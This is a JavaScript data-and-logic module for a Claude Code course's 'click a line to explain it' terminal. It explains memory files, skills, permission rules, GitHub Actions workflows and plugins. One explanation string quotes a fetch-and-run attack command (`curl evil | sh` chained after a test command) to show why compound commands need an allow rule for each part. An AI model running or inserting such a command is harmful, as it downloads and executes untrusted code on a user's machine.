// Output knowledge for the "click a line to explain it" terminal feature: see ../core.js for the shape.
// The Claude Code course (Claude Code 2.1, December 2026): the lab's `> ` prompt is the Claude Code session (prompts, slash commands, `!` shell
// lines), `~/shop $ ` is the shell (claude subcommands, rule/check, cat of settings files). Facts follow content/academy/claude-code/commands.js.

const CTX = {
  'System prompt': 'Claude Code\'s own built-in instructions. They are fixed: you cannot shrink them.',
  'System tools': 'The definitions of the built-in tools (Read, Edit, Bash, Grep …) and of every MCP tool you connected. Each MCP server adds its tool list here, so disconnect the ones you do not use.',
  'Memory files': 'CLAUDE.md files and auto memory, loaded at the start of every session. Keep them short: they are paid for on every turn.',
  Messages: 'The conversation so far: your prompts, Claude\'s answers and every tool result. This is the part that grows, and the part `/compact` shrinks.',
  'Free space': 'What is left before the window is full. Near the limit Claude Code compacts the conversation by itself with a general summary, which loses detail.',
};
const LS = {
  '.gitignore': 'Git\'s list of files to leave untracked.', 'CLAUDE.local.md': 'Your private notes for this project: loaded like CLAUDE.md but git-ignored, so teammates do not get it.', 'CLAUDE.md': 'The project memory Claude reads at the start of every session: commands and conventions, shared through git.',
  'docs/': 'The project\'s documentation folder.', 'package.json': 'The Node project manifest: name, scripts and dependencies.', 'src/': 'The source code.', '.claude/': 'Claude Code\'s project folder: settings.json, skills, commands, agents and worktrees.',
  'deploy/': 'A skill folder: it must contain SKILL.md, and its name becomes the slash command /deploy.', 'explain-errors/': 'A skill folder: SKILL.md inside makes /explain-errors.', 'release/': 'A skill folder: SKILL.md inside makes /release.',
};
const LIST = { allow: 'these run without asking you', ask: 'these always prompt you first', deny: 'these are blocked, and Claude is told why. Deny wins over allow and ask' };

const names = s => s.trim().split(/\s{2,}/);
const rule = (s, list) => {
  const m = /^(\w+)\((.*)\)$/.exec(s); if (!m) return null;
  const tool = { Bash: 'a shell command', Read: 'reading a file', Edit: 'editing or creating a file (it covers every file-editing tool, so there is no separate Write rule)', Write: 'writing a file: this prefix does not exist, use Edit', WebFetch: 'fetching a web page', Grep: 'searching file contents', Glob: 'listing files by pattern' }[m[1]] || 'the tool ' + m[1];
  return `A permission rule in the \`${list}\` list (${LIST[list] || 'a list of rules'}). It covers ${tool}${m[2] ? ' matching `' + m[2] + '`' : ''}.${/\*/.test(m[2]) ? ' `*` matches any text there.' : ''}${m[1] === 'Bash' && list === 'allow' ? ' A compound command (`a && b`) needs an allow rule for every part.' : ''}`;
};
const listOf = (out, i) => { for (let j = i - 1; j >= 0; j--) { const m = /^\s*"(allow|ask|deny|enabledPlugins)":/.exec(out[j].text); if (m) return m[1]; } return ''; };

function claudeMd(t, s) {
  let m;
  if ((m = /^#\s+(.+)$/.exec(s))) return { title: 'CLAUDE.md', body: `The title: the project is called \`${m[1]}\`. CLAUDE.md is plain markdown that Claude loads into context at the start of every session, so keep it short (under about 200 lines) and specific.` };
  if ((m = /^##\s+(.+)$/.exec(s))) return { title: 'CLAUDE.md', body: `A section heading, \`${m[1]}\`: group the instructions so you and Claude can scan them.` };
  if ((m = /^- `(.+?)`: (.+)$/.exec(s))) return { title: 'CLAUDE.md', body: `A command Claude is told to use: \`${m[1]}\` (${m[2]}). Without this line Claude has to guess the package manager and script names, and it will guess wrong sometimes.` };
  if (/^- /.test(s)) return { title: 'CLAUDE.md', body: 'One instruction Claude follows when it works on this code. Specific, checkable rules work better than vague ones, and anything Claude could find by reading the code can be left out.' };
  if (s) return { title: 'CLAUDE.md', body: 'A line of context about the project (what it is and its stack) that Claude reads at the start of every session.' };
  return null;
}
function skillMd(ctx, t, s) {
  let m;
  const body = ctx.out.slice(0, ctx.i).filter(l => l.text.trim() === '---').length >= 2;
  if (s === '---') return { title: 'SKILL.md', body: 'The fence of the YAML frontmatter: the settings of the skill sit between two `---` lines; the prompt is everything after the second one.' };
  if (!body) {
    if ((m = /^name:\s*(.+)$/.exec(s))) return { title: 'SKILL.md', body: `The skill's name, \`${m[1]}\`: it becomes the slash command \`/${m[1]}\`. It defaults to the folder name.` };
    if (/^description:/.test(s)) return { title: 'SKILL.md', body: 'What the skill does and when to use it. Only this description sits in context until the skill runs, and Claude uses it to decide when to invoke the skill on its own.' };
    if (/^argument-hint:/.test(s)) return { title: 'SKILL.md', body: 'The hint shown while you type the command, such as `/release [version]`. It does not validate anything.' };
    if (/^disable-model-invocation:\s*true/.test(s)) return { title: 'SKILL.md', body: '`true`: only you can run this skill (by typing `/release`). Claude will not start it on its own, which is right for workflows with side effects such as a release or deploy.' };
    if (/^allowed-tools:/.test(s)) return { title: 'SKILL.md', body: 'The tools that work without a permission prompt while this skill runs. Everything else is asked or denied as usual.' };
    if ((m = /^- (.+)$/.exec(s))) return { title: 'SKILL.md', body: `A permission rule that is pre-approved during the skill: \`${m[1]}\`, written like the rules in settings.json.` };
    return null;
  }
  if (/^\d+\.\s/.test(s)) return { title: 'SKILL.md', body: 'An instruction for Claude: everything after the frontmatter is the prompt Claude receives when the skill runs.' + (/\$ARGUMENTS/.test(s) ? ' `$ARGUMENTS` is replaced by what you type after the command.' : '') };
  if (/\$ARGUMENTS/.test(s) && !/^!`/.test(s)) return { title: 'SKILL.md', body: '`$ARGUMENTS` is replaced with whatever you type after the command: `/release 1.4.0` makes it `1.4.0`.' };
  if (/^!`.+`$/.test(s)) return { title: 'SKILL.md', body: 'Shell injection: this command runs BEFORE Claude sees the prompt, and its output replaces this line. Claude gets the finished text, so the data is always fresh and costs no tool call.' };
  if (/^\d+\.\s/.test(s)) return { title: 'SKILL.md', body: 'An instruction for Claude: everything after the frontmatter is the prompt Claude receives when the skill runs.' };
  return s ? { title: 'SKILL.md', body: 'Part of the prompt body: this text is what Claude receives (with `$ARGUMENTS` and the `!` commands already filled in).' } : null;
}
const WF = [
  [/^name:\s*(.+)$/, 'The workflow\'s name in the GitHub Actions tab.'],
  [/^on:$/, 'The events that start the workflow.'],
  [/^\s+(issue_comment|pull_request_review_comment):$/, 'Starts on a new comment ($1): this is how a `@claude` mention reaches the workflow.'],
  [/^\s+types: \[(.+)\]$/, 'Only for these actions: $1 (a new comment, not edits or deletions).'],
  [/^jobs:$/, 'The jobs of the workflow.'],
  [/^\s+claude:$/, 'The job id (any name).'],
  [/^\s+if: contains\(github\.event\.comment\.body, '@claude'\)$/, 'Run only when the comment contains `@claude`, so ordinary comments do not start (and pay for) a Claude run.'],
  [/^\s+runs-on: (.+)$/, 'The runner: the machine the job runs on ($1).'],
  [/^\s+permissions:$/, 'What the job\'s GITHUB_TOKEN may do. Give the least that works.'],
  [/^\s+contents: (\w+)$/, 'Repository contents: `$1`. Write lets Claude push commits and branches.'],
  [/^\s+pull-requests: (\w+)$/, 'Pull requests: `$1`. Write lets Claude comment on and update PRs.'],
  [/^\s+issues: (\w+)$/, 'Issues: `$1`. Write lets Claude comment on issues.'],
  [/^\s+id-token: (\w+)$/, 'Permission to request an OIDC token, needed to authenticate to a cloud (Bedrock, Vertex) without stored keys.'],
  [/^\s+actions: (\w+)$/, 'Actions: `$1`. Read lets Claude see the results of CI runs.'],
  [/^\s+steps:$/, 'The steps of the job, run in order.'],
  [/^\s+- uses: actions\/checkout@(\S+)$/, 'Clones the repository into the runner so Claude has code to work on (checkout $1).'],
  [/^\s+fetch-depth: (\d+)$/, 'How much git history to clone: $1 is only the latest commit, which is faster. Raise it when Claude needs the history.'],
  [/^\s+- uses: anthropics\/claude-code-action@(\S+)$/, 'The official Claude Code GitHub Action (version $1): it runs Claude on the runner, reading the comment as its task.'],
  [/^\s+with:$/, 'The inputs of the step above.'],
  [/^\s+anthropic_api_key: \$\{\{ secrets\.(\w+) \}\}$/, 'The API key, read from the repository secret `$1`. Never write a key into the file itself.'],
];

function settingsJson(ctx, t, s) {
  let m;
  if ((m = /^"(permissions)": \{$/.exec(s))) return { title: 'settings.json', body: 'The permission rules of this project: which tool calls run without asking, which always ask, and which are blocked.' };
  if ((m = /^"(allow|ask|deny)": \[$/.exec(s))) return { title: 'settings.json', body: `The \`${m[1]}\` list: ${LIST[m[1]]}.` };
  if (/^"enabledPlugins": \{$/.test(s)) return { title: 'settings.json', body: 'Plugins switched on for this project. Teammates get them after they trust the repository.' };
  if ((m = /^"(\S+@\S+)": (true|false),?$/.exec(s))) return { title: 'settings.json', body: `The plugin \`${m[1]}\` is ${m[2] === 'true' ? 'enabled' : 'disabled'} (plugin@marketplace).` };
  if ((m = /^"(.+)",?$/.exec(s))) { const r = rule(m[1], listOf(ctx.out, ctx.i)); if (r) return { title: 'settings.json', body: r }; }
  if (/^[{}\][],?$/.test(s)) return { title: 'settings.json', body: s[0] === '{' && ctx.i === 0 ? 'The start of the settings file: JSON, kept in the project (shared) or in settings.local.json (just you).' : /^[}\]]/.test(s) ? 'Closes the block opened above.' : 'Opens a block of the JSON.' };
  return null;
}

// jq output of a headless run: a structured answer, or the permission denials
const JQ = {
  tool_name: v => `The tool Claude was denied: \`${v}\`. In headless mode nothing can answer a permission prompt, so anything not pre-approved is denied.`,
  tool_use_id: () => 'The id of that tool call.',
  tool_input: () => 'The input the denied call had.',
  file_path: v => `The file it wanted to change: \`${v}\`.`,
  command: v => `The command it wanted to run: \`${v}\`. Add \`--allowedTools "Bash(${v})"\` to pre-approve exactly it.`,
};
function jqLine(ctx, t, s) {
  let m;
  if (/structured_output/.test(ctx.cmd) && (m = /^"(\w+)": (.+?),?$/.exec(s))) return { title: 'structured_output', body: `A field of your \`--json-schema\`: \`${m[1]}\` = ${m[2]}. Claude filled it in and the answer was validated against the schema, so a script can rely on the shape.` };
  if (/structured_output/.test(ctx.cmd) && /^[{}]$/.test(s)) return { title: 'structured_output', body: 'The final answer as a JSON object that was validated against your `--json-schema`: a script can read its fields without parsing prose.' };
  if (/permission_denials/.test(ctx.cmd)) {
    if (s === '[]') return { title: 'permission_denials', body: 'An empty list: nothing was denied, because the needed tools were pre-approved with `--allowedTools`.' };
    if ((m = /^"(\w+)": (.+?),?$/.exec(s)) && JQ[m[1]]) return { title: 'permission_denials', body: JQ[m[1]](m[2].replace(/^"|"$/g, '')) };
    if (s === '[') return { title: 'permission_denials', body: 'The list of tool calls that were refused during the run. Exit code 0 only means the run finished, not that the task succeeded: read this list.' };
    if (/^[{}\]],?$/.test(s)) return { title: 'permission_denials', body: 'One denied call is an object `{ tool_name, tool_use_id, tool_input }`.' };
  }
  return null;
}

export default {
  id: 'claude',
  cmd: /^(?:claude\b(?!\s+mcp\b)|!)|\bclaude\s+-p\b|\|\s*claude\b/,
  prompt: /^(?:>|~\/shop \$)\s*$/,
  tables: [],
  explain(ctx) {
    const t = ctx.out[ctx.i].text, s = t.trim(), cmd = ctx.cmd.replace(/^!/, '').trim();
    if (!s || /: No such file or directory$/.test(s)) return null;
    if (/^cat\s+(?:\S*\/)?CLAUDE(?:\.local)?\.md$/.test(cmd)) return claudeMd(t, s);
    if (/^cat\s+\S*SKILL\.md$/.test(cmd)) return skillMd(ctx, t, s);
    if (/^cat\s+\S*settings(?:\.local)?\.json$/.test(cmd)) return settingsJson(ctx, t, s);
    if (/^cat\s+\S*\.github\/workflows\/\S+\.ya?ml$/.test(cmd)) { for (const [re, txt] of WF) { const m = re.exec(t); if (m) return { title: 'Workflow', body: txt.replace(/\$(\d)/g, (_, n) => m[n] || '') }; } return null; }
    if (/\bjq\b/.test(cmd)) { const r = jqLine(ctx, t, s); if (r) return r; }
    if (/^ls\b/.test(cmd) && !/No such file/.test(s)) { const ns = names(s); if (ns.length && ns.every(n => LS[n])) return { title: 'Directory listing', body: 'The names in this folder, separated by two spaces. A trailing `/` marks a folder.', rows: ns.map(n => [n, '', LS[n]]) }; }
    let m;
    if ((m = /^\s*(\d+) (CLAUDE(?:\.local)?\.md)$/.exec(t)) && /^wc\b/.test(cmd)) return { title: 'Line count', body: `\`${m[2]}\` has ${m[1]} lines. Keep CLAUDE.md under about 200 lines: every line is loaded into every session, and long files are followed less reliably.` };
    if ((m = /^\s+\/(\S+?)(?: (\[.*?\]))?\s{2,}.*\s{2,}(you only|you or Claude)$/.exec(t)))
      return { title: 'A skill', body: `The skill \`/${m[1]}\`${m[2] ? ' (argument ' + m[2] + ')' : ''}. The description is cut to fit the listing. \`${m[3]}\`: ${m[3] === 'you only' ? 'only you can run it (`disable-model-invocation: true`); Claude will not start it by itself.' : 'you can type it, and Claude may also run it on its own when the description fits the task.'}` };
    if ((m = /^\s+(User|Project|Local)\s+(\S+)\s+(\d+) lines?(?: \((.+)\))?$/.exec(t))) return { title: 'Memory file', body: `${{ User: 'Your personal memory, loaded in every project.', Project: 'The project memory, shared through git.', Local: 'Your private notes for this project.' }[m[1]]} \`${m[2]}\` has ${m[3]} line${m[3] === '1' ? '' : 's'}${m[4] ? ' (' + m[4] + ')' : ''}. Files appear in this list from broad to specific; one that is not listed is not in context.` };
    if ((m = /^\s+(System prompt|System tools|Memory files|Messages|Free space)\s+(\S+)\s+\((\d+)%\)$/.exec(t))) return { title: m[1], body: `${m[2]} tokens, ${m[3]}% of the window. ${CTX[m[1]]}` };
    if ((m = /^\s+(\S+@\S+)\s+(\S+)\s+(user|project|local)\s+(enabled|disabled)$/.exec(t))) return { title: 'An installed plugin', body: `\`${m[1]}\` version ${m[2]}, installed at ${m[3]} scope (${{ user: 'for you everywhere', project: 'for this project: it is written to .claude/settings.json', local: 'for you in this project only' }[m[3]]}), currently ${m[4]}.` };
    if ((m = /^\s+(\S+)\s+(\S+\/\S+)$/.exec(t)) && /marketplace list/.test(cmd)) return { title: 'A marketplace', body: `The marketplace \`${m[1]}\`, added from \`${m[2]}\` (a GitHub repo). Plugins are installed from it as \`name@${m[1]}\`.` };
    if ((m = /^(\/\S+?)\s+([0-9a-f]{7,}) \[(.+)\]$/.exec(t)) || (m = /^(\S+)\s+([0-9a-f]{7,}) \[(.+)\]$/.exec(t))) return { title: 'A worktree', body: `A checkout of the repository at \`${m[1]}\`, at commit ${m[2]}, on branch \`${m[3]}\`. The first line is your main checkout; \`claude -w name\` adds one under .claude/worktrees/, so parallel sessions do not edit the same files.` };
    if (/^\s+[0-9a-f]{7} \S/.test(t) && /^\/\S+/.test(cmd) && ctx.out.some(l => /Shell injection ran first/.test(l.text))) {
      const after = ctx.out.slice(0, ctx.i).findLastIndex(l => /Prompt Claude receives:/.test(l.text)) >= 0;
      return after ? { title: 'The prompt', body: 'A line of the finished prompt: the commit list pasted in by the shell injection.' } : { title: 'Shell injection output', body: 'One line of the command\'s output, a commit (short hash and subject). It replaces the `!` line in the prompt.' };
    }
    if (/^\/\S+/.test(cmd) && ctx.out.slice(0, ctx.i).some(l => /^Prompt Claude receives:$/.test(l.text)) && /^\s{2}/.test(t)) return { title: 'The prompt', body: 'A line of the finished prompt Claude receives: the skill body with `$ARGUMENTS` replaced and the `!` command output pasted in. This text, not the file, is what the model reads.' };
    if (/\bclaude\s+agents\b/.test(cmd) && s === '[]') return { title: 'Background sessions', body: 'An empty JSON list: no background sessions are active. `claude --bg "task"` starts one; `claude agents --json` prints the active ones for scripts.' };
    if (/\bclaude\s+-p\b|\|\s*claude\b/.test(cmd) && !/structured_output|permission_denials/.test(cmd) && !/^error:/.test(s)) return { title: 'Claude\'s answer', body: 'The answer of the headless run (`claude -p`), printed on stdout so it can be piped on (here the `result` text). Exit code 0 means the run finished, not that the answer is right.' };
    return null;
  },
  lines: [
    // inside a session
    [/^Context usage: (\S+) \/ (\S+) tokens \((\d+)%\)$/, 'The context window: $1 of $2 tokens are used ($3%). Near the limit Claude Code compacts by itself with a general summary, so compact earlier with `/compact <what to keep>`, or `/clear` between tasks.'],
    [/^Largest item: (.+) \((\S+) tokens\), turn (\d+)$/, 'The single biggest thing in the conversation: `$1`, $2 tokens, added at turn $3. One big log or file can outweigh an hour of chat: read it with grep or tail instead, or `/clear` after you are done with it.'],
    [/^\(Simplified[.:] (.+)\)$/, 'The lab shows a shortened version of this display. Real Claude Code: $1'],
    [/^Compacted the conversation: messages (\S+) → (\S+) tokens\.$/, '`/compact` replaced the old conversation with a summary: the messages went from $1 to $2 tokens. Details that did not make it into the summary are gone.'],
    [/^Summary kept: (.+)$/, 'The focus you gave `/compact`: the summary keeps "$1" in detail and condenses the rest.'],
    [/^CLAUDE\.md is re-read from disk\.$/, 'CLAUDE.md is not part of what gets summarized: it is loaded again from the file after a compact, so its rules survive.'],
    [/^Started a new conversation\. The previous one is saved( as ".+")?; `\/resume` finds it\.$/, '`/clear` began an empty conversation. The old one was saved$1, and `/resume` brings it back.'],
    [/^Session totals reset\. CLAUDE\.md and tools load again as usual\.$/, 'The usage totals start from zero and the context is empty, but CLAUDE.md, settings and tools load again as at any start: lasting rules belong in CLAUDE.md, not in chat.'],
    [/^Session$/, 'The heading of the `/usage` display.'],
    [/^\s+Estimated cost\s+(\S+)$/, 'The session\'s estimated spend so far: $1. It is an estimate; for CI read `total_cost_usd` from `claude -p --output-format json`.'],
    [/^\s+Context now\s+(\S+) tokens$/, 'How full the context window is right now: $1 tokens. Every turn re-sends it, so it is what drives cost.'],
    [/^Read (\S+) \((\S+) tokens\)\. Claude explains \S+ in a few paragraphs\.$/, 'The lab\'s stand-in for a prompt with an `@` file mention: `$1` was loaded into context ($2 tokens) together with your prompt, so Claude did not have to search for it. Real Claude Code then streams its answer.'],
    [/^Claude searches with Grep and reads (\d+) files \(\+(\S+) tokens\), then answers\.$/, 'A vague prompt: Claude has to search (Grep) and read $1 files first, spending $2 tokens of context before it answers. Naming the file with `@path` or giving the exact symptom avoids that.'],
    [/^Explored the repo: (.+)\.$/, '`/init` looked at the project ($1) to learn its commands and layout.'],
    [/^Wrote CLAUDE\.md \((\d+) lines\)\. Review it, trim it, then commit it\.$/, '`/init` wrote a first CLAUDE.md of $1 lines. It is a draft: delete what Claude could find by itself, add the gotchas only your team knows, then commit it.'],
    [/^Memory files loaded in this session \(broadest first\):$/, '`/memory` lists every memory file in context, from the most general (yours) to the most specific. A file that is not listed is not loaded.'],
    [/^Auto memory: (\w+) · (.+)$/, 'Auto memory is $1: Claude writes notes about the project for itself in `$2`, and reads them next session.'],
    [/^Project skills \((.+)\)$/, 'Skills found in `$1`: each folder with a SKILL.md is a slash command.'],
    [/^Commands \((.+), still supported\)$/, 'The older single-file commands in `$1`. They still work and behave like skills.'],
    [/^\(Simplified listing\. Only each description sits in context until a skill runs\.\)$/, 'Only each skill\'s short description is in context; the full body is loaded when the skill runs, so many skills cost little.'],
    [/^Running \/(\S+) with arguments "(.*)"$/, 'The skill `/$1` started with the argument `$2`: it will replace `$ARGUMENTS` in the skill\'s prompt.'],
    [/^Shell injection ran first:$/, 'Before Claude sees anything, the `!` command in the skill was run by your shell, and its output replaced the `!` line.'],
    [/^\s+!`(.+)` →$/, 'The shell command `$1` from the skill; its output follows, indented.'],
    [/^Prompt Claude receives:$/, 'The finished prompt after substitution: this is what the model actually reads.'],
    [/^While this skill runs, its allowed-tools work without prompts\.$/, 'The `allowed-tools` of the skill\'s frontmatter are pre-approved only while it runs.'],
    // permission rules (lab helpers `rule` and `check`)
    [/^Added (allow|ask|deny) rule (.+) to (\S+)$/, 'The $1 rule `$2` was saved in `$3`. Allow rules run without asking, ask rules always prompt, deny rules block (and win over the others).'],
    [/^⚠ Write\(path\) rules match nothing\. Use Edit\(path\): it covers every file-editing tool\.$/, 'A trap: the tool name for file changes in permission rules is `Edit`, which covers every file-editing tool. A `Write(…)` rule never matches, so it protects nothing.'],
    [/^(Bash|Read|Edit|Write|WebFetch|Grep|Glob)\((.*)\)$/, 'The tool request being tested: tool `$1` with `$2`. Below, the rules it matches and the decision.'],
    [/^\s+part: (.+)$/, 'A compound command is split into its parts, and each part is checked on its own: `$1`.'],
    [/^\s+(allow|ask|deny) rule (.+)$/, 'The $1 rule `$2` matches here. Checks run deny, then ask, then allow, and the first match decides.'],
    [/^\s+no rule matches → default mode asks$/, 'No rule covers this: in the default permission mode, Claude asks you.'],
    [/^Decision: ALLOW \(runs without asking\)$/, 'An allow rule matched and no deny or ask rule did: the call runs without a prompt.'],
    [/^Decision: DENY \(blocked; Claude is told why\)$/, 'A deny rule matched: the call is blocked, and Claude is told why so it can choose another way. Deny beats allow.'],
    [/^Decision: ASK \(you get a prompt\)$/, 'You get a prompt for this call, because an ask rule matched or nothing allows it.'],
    [/^Every part of a compound command needs its own allow rule\.$/, 'A command joined with `&&`, `;` or `|` runs only without a prompt if every part is allowed. That stops `npm run test && curl evil | sh` from riding on the allow rule for `npm run test`.'],
    // plugins
    [/^Added marketplace (\S+) from (\S+) \((\d+) plugins\) in (\w+) settings$/, 'The marketplace `$1` ($2, $3 plugins) is registered in your $4 settings. Nothing is installed yet: `claude plugin install name@$1` does that.'],
    [/^Installed (\S+) (\S+) at (\w+) scope \((.+)\)$/, 'Plugin `$1` version $2 was installed at $3 scope. $4'],
    [/^It loads in your next session\. Its skills run as \/(\S+)\.$/, 'A new plugin loads at the next start. Plugin skills are namespaced as `/plugin:skill`, so they do not clash with your own.'],
    [/^(\S+) (\d+\.\d+\.\d+): (.+)$/, 'The plugin `$1` version $2: $3.'],
    [/^\s+(Skills|Agents|Hooks|MCP)\s+(.+)$/, 'What the plugin ships under $1: $2. (`–` means none.)'],
    [/^\s+Projected context cost: (.+)$/, 'About how much context the plugin adds to every session: $1, mostly its skill descriptions.'],
    [/^⚠ Hooks and MCP servers run code on your machine\. Read them before you enable a plugin\.$/, 'A plugin can ship hooks (commands run on events) and MCP servers (programs): both run as you. Read them before enabling a plugin from someone else.'],
    [/^Validating (\S+)$/, '`claude plugin validate` checks the manifest and the files of the plugin in `$1`.'],
    [/^\s+✔ (\S+) \((.+)\)$/, 'The check passed for `$1` ($2): the manifest is valid.'],
    [/^\s+✔ (\S+)$/, 'The check passed for `$1`: it is in the right place and its frontmatter parses.'],
    [/^Validation passed$/, 'The plugin parses and its files are well formed: safe to load with `--plugin-dir`.'],
    [/^Claude Code · (\S+) · plugin (\S+) loaded from (\S+) for this session only$/, 'A session started in `$1` with the plugin `$2` loaded from the folder `$3` for this run only: the way to try a plugin before installing it.'],
    [/^\/(\S+) is available\. \(Session closed; back to your shell\.\)$/, 'The plugin\'s skill is `/$1` in that session. The lab closes the session straight away and returns you to the shell.'],
    [/^Plugin (\S+) is not installed$/, 'There is no installed plugin `$1`, so it cannot be enabled, disabled or removed. `claude plugin list` shows what is installed.'],
    // background sessions and worktrees
    [/^Started background session (\w+): "(.+)"$/, 'The task runs in the background as session `$1`: "$2". Your terminal is free; the session keeps working.'],
    [/^Check on it: claude logs (\w+) · open it: claude attach \w+ · list: claude agents$/, 'How to follow it: `claude logs $1` prints what it did, `claude attach $1` opens it interactively, `claude agents` lists all background sessions.'],
    [/^\[(\w+)\] (.+)$/, 'A line of the background session `$1`\'s log (`claude logs $1`): $2'],
    [/^\(Lab: Claude Code (?:creates|reuses) the worktree (\S+?)(?: on a new branch)? and opens the interactive session there.*\)$/, '`claude -w` gives this session its own git worktree at `$1` (a second checkout on its own branch), so its edits cannot collide with other sessions in the main checkout. The real command then opens the full-screen session inside it; the lab only narrates that.'],
    [/^\(Lab: claude -c reopens the most recent conversation.*\)$/, '`claude -c` (`--continue`) reopens the latest conversation started in this folder, history included. The real command opens the interactive screen; the lab only narrates that.'],
    [/^\(Branch names are chosen by Claude Code and vary by version\.\)$/, 'The branch name of a worktree is picked by Claude Code (here it is the worktree name); do not script on it.'],
    [/^Stopped (\w+)\. Its conversation is kept: claude attach \w+ resumes it\.$/, 'Session `$1` was stopped. Its conversation was saved, so `claude attach $1` can pick it up again.'],
    [/^\(Fields simplified for the lab\.\)$/, 'The real `claude agents --json` prints more fields for each session.'],
    [/^Attached to (\w+)\. \(.+\)$/, 'You are now inside background session `$1`. `←` goes back to the agent view and Ctrl+Z to your shell; the session keeps running either way.'],
    [/^\(Starts an interactive session here\. In this lab, try --bg "task" or -w <name>\.\)$/, 'Plain `claude` opens the interactive session in this folder. The lab cannot show a live session, so it points you to `--bg` and `-w`.'],
    [/^error: unknown option '--max-tokens'$/, 'Claude Code has no `--max-tokens` option, so it exits with code 1 without running anything. To cap spend in headless mode use `--max-budget-usd`; `--max-turns` limits the agentic turns.'],
    [/^error: unknown option '-c' \(this lab supports (.+)\)$/, 'The lab only simulates $1. In real Claude Code `-c` (`--continue`) is valid: it continues the most recent conversation in this folder.'],
    [/^error: unknown option '(\S+)'$/, 'Claude Code does not know the option `$1`, so it exits with code 1 without running anything. `claude --help` lists the valid ones.'],
    // the GitHub Action file's triggers are explained in explain(); a session's `!` helpers are shell output
    [/^\.claude\/$/, 'The only entry in this folder: the project folder `.claude/` (hidden files show because of `-a`).'],
  ],
};
